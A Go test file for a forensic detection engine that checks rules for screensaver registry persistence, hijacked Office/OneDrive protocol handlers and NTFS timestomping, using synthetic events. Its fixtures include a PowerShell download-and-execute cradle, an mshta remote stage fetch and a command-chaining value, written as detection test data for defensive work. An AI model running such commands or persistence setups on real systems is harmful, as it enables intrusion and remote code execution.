package detect

import (
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestWindowsScreensaverPersistenceRule(t *testing.T) {
	base := time.Date(2026, 5, 1, 10, 0, 0, 0, time.UTC)
	mk := func(id, evType, regPath, valData, filePath, cmdLine string, off time.Duration) model.Event {
		extra := map[string]string{}
		if valData != "" {
			extra["value_data"] = valData
		}
		return model.Event{
			ID:           id,
			CaseID:       "case-w10",
			Host:         "WKSTN-01",
			User:         "alice",
			Timestamp:    base.Add(off),
			EventType:    evType,
			RegistryPath: regPath,
			FilePath:     filePath,
			CommandLine:  cmdLine,
			Extra:        extra,
		}
	}

	scrKey := `HKCU\Control Panel\Desktop\SCRNSAVE.EXE`
	events := []model.Event{
		// Positives:
		// 1. Non-.scr executable via registry_persistence extra["value_data"].
		mk("s-exe", model.EventRegistryPersistence, scrKey, `C:\Windows\System32\cmd.exe /c C:\Temp\run.bat`, "", "", 0),
		// 2. .scr residing in user-writable Temp directory via registry_value_observed.
		mk("s-user-scr", "registry_value_observed", `HKU\S-1-5-21-1000-2000-3000-1001\Control Panel\Desktop\SCRNSAVE.EXE`, `C:\Users\alice\AppData\Local\Temp\persist.scr`, "", "", time.Minute),
		// 3. .scr residing in ProgramData via FilePath.
		mk("s-progdata", model.EventRegistryPersistence, scrKey, "", `C:\ProgramData\beacon.scr`, "", 2*time.Minute),
		// 4. PowerShell script via CommandLine.
		mk("s-ps1", "registry_value_observed", scrKey, "", "", `powershell.exe -ep bypass -f C:\Users\Public\task.ps1`, 3*time.Minute),
		// 5. Custom .scr outside System32/SysWOW64.
		mk("s-other-dir", model.EventRegistryPersistence, scrKey, `C:\Tools\custom.scr`, "", "", 4*time.Minute),
		// 6. Spoofed path containing \Windows\System32\ under user-writable directory.
		mk("s-spoof", model.EventRegistryPersistence, scrKey, `C:\Users\Public\Windows\System32\fake.scr`, "", "", 5*time.Minute),
		// 7. Non-.scr DLL in System32.
		mk("s-dll", model.EventRegistryPersistence, scrKey, `C:\Windows\System32\payload.dll`, "", "", 6*time.Minute),

		// Negatives (benign stock Windows screensavers & unrelated events):
		mk("n-scrnsave", model.EventRegistryPersistence, scrKey, `C:\Windows\System32\scrnsave.scr`, "", "", 7*time.Minute),
		mk("n-ribbons", "registry_value_observed", scrKey, `C:\Windows\System32\Ribbons.scr`, "", "", 8*time.Minute),
		mk("n-syswow", model.EventRegistryPersistence, scrKey, `C:\Windows\SysWOW64\Bubbles.scr`, "", "", 9*time.Minute),
		mk("n-env", model.EventRegistryPersistence, scrKey, `%SystemRoot%\System32\Mystify.scr`, "", "", 10*time.Minute),
		mk("n-quoted", model.EventRegistryPersistence, scrKey, `"C:\Windows\System32\PhotoScreensaver.scr"`, "", "", 11*time.Minute),
		mk("n-empty", model.EventRegistryPersistence, scrKey, "", "", "", 12*time.Minute),
		mk("n-other-key", model.EventRegistryPersistence, `HKCU\Control Panel\Desktop\ScreenSaveActive`, "1", "", "", 13*time.Minute),
		mk("n-other-type", model.EventProcessCreate, scrKey, `C:\Temp\evil.exe`, "", "", 14*time.Minute),
	}

	r := windowsScreensaverPersistenceRule{}
	got := r.Evaluate(events)
	wantIDs := map[string]bool{
		"s-exe":       true,
		"s-user-scr":  true,
		"s-progdata":  true,
		"s-ps1":       true,
		"s-other-dir": true,
		"s-spoof":     true,
		"s-dll":       true,
	}
	if len(got) != len(wantIDs) {
		t.Fatalf("got %d findings, want %d: %+v", len(got), len(wantIDs), got)
	}
	for _, f := range got {
		evID := f.SupportingEvents[0]
		if !wantIDs[evID] {
			t.Errorf("unexpected finding for event %q: %s", evID, f.Title)
		}
		if f.RuleID != "windows-screensaver-persistence" {
			t.Errorf("RuleID = %q, want windows-screensaver-persistence", f.RuleID)
		}
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: got %s/%s, want high/high", evID, f.Severity, f.Confidence)
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1546.002" {
			t.Errorf("%s: techniques = %v, want [T1546.002]", evID, f.Techniques)
		}
	}
}

func TestRegistryPersistenceExtended_OfficeOneDriveProtocolHandlers(t *testing.T) {
	base := time.Date(2026, 5, 1, 11, 0, 0, 0, time.UTC)
	mk := func(id, regPath, filePath string, snapshot bool, off time.Duration) model.Event {
		extra := map[string]string{"registry_persistence_type": "shell_open_command"}
		if snapshot {
			extra["registry_observation"] = "snapshot"
		}
		return model.Event{
			ID:           id,
			CaseID:       "case-w10",
			Host:         "WKSTN-01",
			User:         "alice",
			Timestamp:    base.Add(off),
			EventType:    model.EventRegistryPersistence,
			RegistryPath: regPath,
			FilePath:     filePath,
			Extra:        extra,
		}
	}

	sidPrefix := `HKEY_USERS\S-1-5-21-1000000000-2000000000-3000000000-1001_Classes\`
	events := []model.Event{
		// Benign enterprise Microsoft Office / OneDrive protocol handlers (MUST be suppressed):
		mk("ok-odopen-user", sidPrefix+`odopen\shell\open\command\(default)`, `"C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /url "%1"`, true, 0),
		mk("ok-odopen-pf", sidPrefix+`odopen\shell\open\command\(default)`, `"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /url "%1"`, false, time.Minute),
		mk("ok-grvopen", sidPrefix+`grvopen\shell\open\command\(default)`, `"C:\Program Files\Microsoft Office\Root\Office16\GROOVE.EXE" /open "%1"`, true, 2*time.Minute),
		mk("ok-mssp", sidPrefix+`mssharepointclient\shell\open\command\(default)`, `"C:\Program Files (x86)\Microsoft Office\root\Office16\protocolhandler.exe" "%1"`, false, 3*time.Minute),
		mk("ok-loop-empty", sidPrefix+`.loop\shell\open\command\(default)`, ``, true, 4*time.Minute),
		mk("ok-whiteboard", sidPrefix+`.whiteboard\shell\open\command\(default)`, `"C:\Windows\System32\LaunchWinApp.exe" "%1"`, false, 5*time.Minute),
		mk("ok-note", sidPrefix+`.note\shell\open\command\(default)`, `"C:\Program Files\Microsoft Office\Root\Office16\ONENOTE.EXE" "%1"`, false, 6*time.Minute),
		mk("ok-fluid", sidPrefix+`.fluid\shell\open\command\(default)`, `"%1" %*`, true, 7*time.Minute),

		// Hijacked Office / OneDrive ProgIDs (MUST STILL fire!):
		mk("bad-odopen-ps", sidPrefix+`odopen\shell\open\command\(default)`, `powershell.exe -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')"`, false, 8*time.Minute),
		mk("bad-grvopen-cmd", sidPrefix+`grvopen\shell\open\command\(default)`, `cmd.exe /c C:\Temp\payload.exe`, true, 9*time.Minute),
		mk("bad-fluid-mshta", sidPrefix+`.fluid\shell\open\command\(default)`, `mshta.exe http://198.51.100.10/stage.hta`, false, 10*time.Minute),
		mk("bad-note-wscript", sidPrefix+`.note\shell\open\command\(default)`, `wscript.exe C:\Users\alice\Downloads\dropper.vbs`, false, 11*time.Minute),
		mk("bad-whiteboard-pub", sidPrefix+`.whiteboard\shell\open\command\(default)`, `C:\Users\Public\OneDrive.exe /url "%1"`, false, 12*time.Minute),
		mk("bad-loop-chain", sidPrefix+`.loop\shell\open\command\(default)`, `"C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" & calc.exe`, false, 13*time.Minute),
		mk("bad-mssp-cscript", sidPrefix+`mssharepointclient\shell\open\command\(default)`, `cscript.exe //nologo C:\Temp\evil.js`, false, 14*time.Minute),
		// Unrelated ProgID (MUST STILL fire):
		mk("bad-other-progid", sidPrefix+`customproto\shell\open\command\(default)`, `"C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" "%1"`, false, 15*time.Minute),
	}

	r := registryPersistenceExtended{}
	got := r.Evaluate(events)
	wantIDs := map[string]bool{
		"bad-odopen-ps":      true,
		"bad-grvopen-cmd":    true,
		"bad-fluid-mshta":    true,
		"bad-note-wscript":   true,
		"bad-whiteboard-pub": true,
		"bad-loop-chain":     true,
		"bad-mssp-cscript":   true,
		"bad-other-progid":   true,
	}
	if len(got) != len(wantIDs) {
		t.Fatalf("got %d findings, want %d: %+v", len(got), len(wantIDs), got)
	}
	for _, f := range got {
		evID := f.SupportingEvents[0]
		if !wantIDs[evID] {
			t.Errorf("unexpected finding for benign Office/OneDrive handler %q: %s", evID, f.Title)
		}
	}
}

func TestNTFSTimestompingIndicator_InstallerDirFPSuppression(t *testing.T) {
	fnTime := time.Date(2026, 5, 10, 12, 0, 0, 123456700, time.UTC)
	mk := func(id, filePath string, siTime time.Time) model.Event {
		return model.Event{
			ID:           id,
			CaseID:       "case-w10",
			Host:         "WKSTN-01",
			Timestamp:    siTime,
			ArtifactType: model.ArtifactMFT,
			EventType:    model.EventFilesystemCreated,
			FilePath:     filePath,
			Extra: map[string]string{
				"mft_file_reference": "2048-1",
				"record_type":        "file",
				"fn_created":         fnTime.Format(time.RFC3339Nano),
			},
		}
	}

	events := []model.Event{
		// Suppressed: MSI/package installer preserving older $SI timestamps under Program Files / Program Files (x86) / WinSxS.
		mk("ok-pf-msi", `C:\Program Files\VendorApp\bin\app.exe`, time.Date(2024, 1, 15, 8, 0, 0, 0, time.UTC)),
		mk("ok-pf86-msi", `C:\Program Files (x86)\CommonSuite\helper.dll`, fnTime.Add(-400*24*time.Hour)),
		mk("ok-winsxs-msi", `C:\Windows\WinSxS\amd64_pkg_1.0\module.dll`, time.Date(2025, 1, 1, 0, 0, 0, 0, time.UTC)),

		// Must STILL fire: future-dated $SI > $FN inside Program Files / WinSxS!
		mk("bad-pf-future", `C:\Program Files\VendorApp\bin\tampered.exe`, fnTime.Add(30*24*time.Hour)),
		mk("bad-winsxs-future", `C:\Windows\WinSxS\amd64_pkg_1.0\future.dll`, fnTime.Add(15*24*time.Hour)),

		// Must STILL fire: user-writable / staging / system-root attack locations with backdated $SI < $FN!
		mk("bad-users", `C:\Users\alice\Downloads\loader.exe`, fnTime.Add(-48*time.Hour)),
		mk("bad-temp", `C:\Temp\drop.exe`, fnTime.Add(-48*time.Hour)),
		mk("bad-progdata", `C:\ProgramData\svc.dll`, fnTime.Add(-48*time.Hour)),
		mk("bad-wintemp", `C:\Windows\Temp\stage.ps1`, fnTime.Add(-48*time.Hour)),
		mk("bad-perflogs", `C:\PerfLogs\tool.exe`, fnTime.Add(-48*time.Hour)),
		mk("bad-sys32-zero", `C:\Windows\System32\implant.exe`, time.Date(2025, 6, 1, 0, 0, 0, 0, time.UTC)),
		mk("bad-syswow-zero", `C:\Windows\SysWOW64\implant32.dll`, time.Date(2025, 6, 1, 0, 0, 0, 0, time.UTC)),
		// Spoofed "Program Files" under Users directory must NOT be suppressed!
		mk("bad-spoof-pf", `C:\Users\alice\Program Files\evil.exe`, fnTime.Add(-48*time.Hour)),
	}

	r := ntfsTimestompingIndicatorRule{}
	got := r.Evaluate(events)
	wantIDs := map[string]bool{
		"bad-pf-future":     true,
		"bad-winsxs-future": true,
		"bad-users":         true,
		"bad-temp":          true,
		"bad-progdata":      true,
		"bad-wintemp":       true,
		"bad-perflogs":      true,
		"bad-sys32-zero":    true,
		"bad-syswow-zero":   true,
		"bad-spoof-pf":      true,
	}
	if len(got) != len(wantIDs) {
		t.Fatalf("got %d findings, want %d: %+v", len(got), len(wantIDs), got)
	}
	for _, f := range got {
		evID := f.SupportingEvents[0]
		if !wantIDs[evID] {
			t.Errorf("unexpected finding for %q: %s", evID, f.Title)
		}
	}
}
